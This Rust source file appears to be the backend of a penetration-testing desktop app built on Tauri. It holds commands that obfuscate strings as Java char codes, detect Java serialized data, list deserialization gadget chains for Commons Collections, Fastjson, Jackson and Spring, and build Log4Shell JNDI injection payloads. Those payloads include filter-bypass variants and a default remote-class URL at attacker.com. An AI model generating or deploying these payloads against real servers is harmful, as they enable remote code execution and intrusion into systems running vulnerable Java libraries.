#[tauri::command]
pub fn java_unicode_encode(input: &str) -> String {
    input
        .chars()
        .map(|ch| {
            if ch.is_ascii() {
                ch.to_string()
            } else {
                format!("\\u{:04x}", ch as u32)
            }
        })
        .collect()
}

#[tauri::command]
pub fn java_charcode_build(input: &str, style: &str) -> String {
    match style {
        "char" => {
            let codes: Vec<_> = input.bytes().map(|b| format!("(char){b}")).collect();
            format!("String s = {};", codes.join(" + "))
        }
        "byte" => {
            let codes: Vec<_> = input.bytes().map(|b| b.to_string()).collect();
            format!(
                "byte[] b = {{{}}}; String s = new String(b);",
                codes.join(", ")
            )
        }
        "hex" => {
            let hex: Vec<_> = input.bytes().map(|b| format!("\\x{b:02x}")).collect();
            hex.join("")
        }
        "concat" => input.chars().map(|ch| format!("\"{ch}\"")).collect::<Vec<_>>().join(" + "),
        "fromcharcode" => {
            let codes: Vec<_> = input.bytes().map(|b| b.to_string()).collect();
            format!("String.fromCharCode({})", codes.join(","))
        }
        other => format!("Unknown style: {other}. Use: char, byte, hex, fromcharcode"),
    }
}

#[tauri::command]
pub fn java_serial_detect(input: &str) -> String {
    let trimmed = input.trim();
    let bytes = if trimmed.starts_with("aced0005") || trimmed.starts_with("AC ED 00 05") {
        hex::decode(trimmed.replace(' ', "")).ok()
    } else if trimmed.starts_with("rO0") || trimmed.contains("aced") {
        use base64::Engine;
        base64::engine::general_purpose::STANDARD.decode(trimmed).ok()
    } else {
        None
    };

    let Some(data) = bytes else {
        return "未识别为 Java 序列化数据\nMagic: AC ED 00 05 (hex) 或 rO0AB (base64 开头)".into();
    };

    if data.len() < 4 || data[0] != 0xAC || data[1] != 0xED {
        return "Magic bytes 不匹配 Java serialization".into();
    }

    let preview = hex::encode(&data[..data.len().min(64)]);
    format!(
        "Java Serialization Stream detected\n\
         Stream Version: {:02x}{:02x}\n\
         Length: {} bytes\n\
         Hex Preview: {}...\n\n\
         提示: 可使用 ysoserial 生成/分析 Gadget 链\n\
         常见: CommonsCollections, CommonsBeanutils, URLDNS, JRMP"
        ,
        data[2], data[3],
        data.len(),
        preview
    )
}

#[tauri::command]
pub fn java_gadget_hints(library: &str) -> Result<String, String> {
    let hints = match library {
        "commons-collections" => CC_GADGETS,
        "commons-beanutils" => CB_GADGETS,
        "fastjson" => FASTJSON_GADGETS,
        "jackson" => JACKSON_GADGETS,
        "spring" => SPRING_GADGETS,
        "all" => {
            return Ok(format!(
                "=== CommonsCollections ===\n{}\n\n=== Beanutils ===\n{}\n\n=== Fastjson ===\n{}\n\n=== Jackson ===\n{}\n\n=== Spring ===\n{}",
                CC_GADGETS.join("\n"),
                CB_GADGETS.join("\n"),
                FASTJSON_GADGETS.join("\n"),
                JACKSON_GADGETS.join("\n"),
                SPRING_GADGETS.join("\n")
            ));
        }
        other => return Err(format!("Unknown library: {other}")),
    };
    Ok(hints.join("\n"))
}

#[tauri::command]
pub fn log4j_payload_build(jndi_url: &str, variant: &str) -> Result<String, String> {
    let url = if jndi_url.trim().is_empty() {
        "ldap://attacker.com/Exploit"
    } else {
        jndi_url.trim()
    };

    let mut out = Vec::new();
    match variant {
        "basic" => {
            out.push(format!("${{jndi:{url}}}"));
            out.push(format!("${{jndi:ldap://{url}}}"));
        }
        "bypass" => {
            out.push(format!("${{${{::-j}}ndi:{url}}}"));
            out.push(format!("${{${{lower:j}}ndi:{url}}}"));
            out.push(format!("${{${{upper:j}}ndi:{url}}}"));
            out.push(format!("${{j${{::-n}}di:{url}}}"));
            out.push(format!("${{${{env:NaN:-j}}ndi:{url}}}"));
        }
        "lookup" => {
            out.push(format!("${{jndi:dns://{url}}}"));
            out.push(format!("${{jndi:rmi://{url}}}"));
            out.push(format!("${{jndi:iiop://{url}}}"));
        }
        "all" => {
            for v in ["basic", "bypass", "lookup"] {
                let section = log4j_payload_build(url, v)?;
                out.push(format!("=== {v} ===\n{section}"));
            }
            return Ok(out.join("\n\n"));
        }
        other => return Err(format!("Unknown variant: {other}")),
    }

    Ok(out.join("\n"))
}

const CC_GADGETS: &[&str] = &[
    "CommonsCollections1 - TransformingComparator + ChainedTransformer",
    "CommonsCollections2 - PriorityQueue + TransformingComparator",
    "CommonsCollections3 - TrAXFilter + InstantiateTransformer",
    "CommonsCollections5 - BadAttributeValueExpException + TiedMapEntry",
    "CommonsCollections6 - HashSet + TiedMapEntry + LazyMap",
    "CommonsCollections7 - Hashtable + LazyMap",
    "URLDNS - HashMap + URL (safe detection)",
];

const CB_GADGETS: &[&str] = &[
    "CommonsBeanutils1 - PriorityQueue + BeanComparator + TemplatesImpl",
    "CommonsBeanutils2 - TemplatesImpl + BeanComparator",
];

const FASTJSON_GADGETS: &[&str] = &[
    "JdbcRowSetImpl -> JNDI lookup",
    "TemplatesImpl -> bytecode execution",
    "BasicDataSource -> DBCP JNDI",
    "BCEL ClassLoader (1.2.24-1.2.47 bypass)",
];

const JACKSON_GADGETS: &[&str] = &[
    "DefaultTyping + JdbcRowSetImpl",
    "SpringAbstractBeanFactoryPointcutAdvisor",
    "C3P0RefDataSource",
];

const SPRING_GADGETS: &[&str] = &[
    "ClassPathXmlApplicationContext -> XXE/RCE",
    "MethodInvokeTypeProvider -> SpEL",
    "Spring1/2 (historical chains)",
];
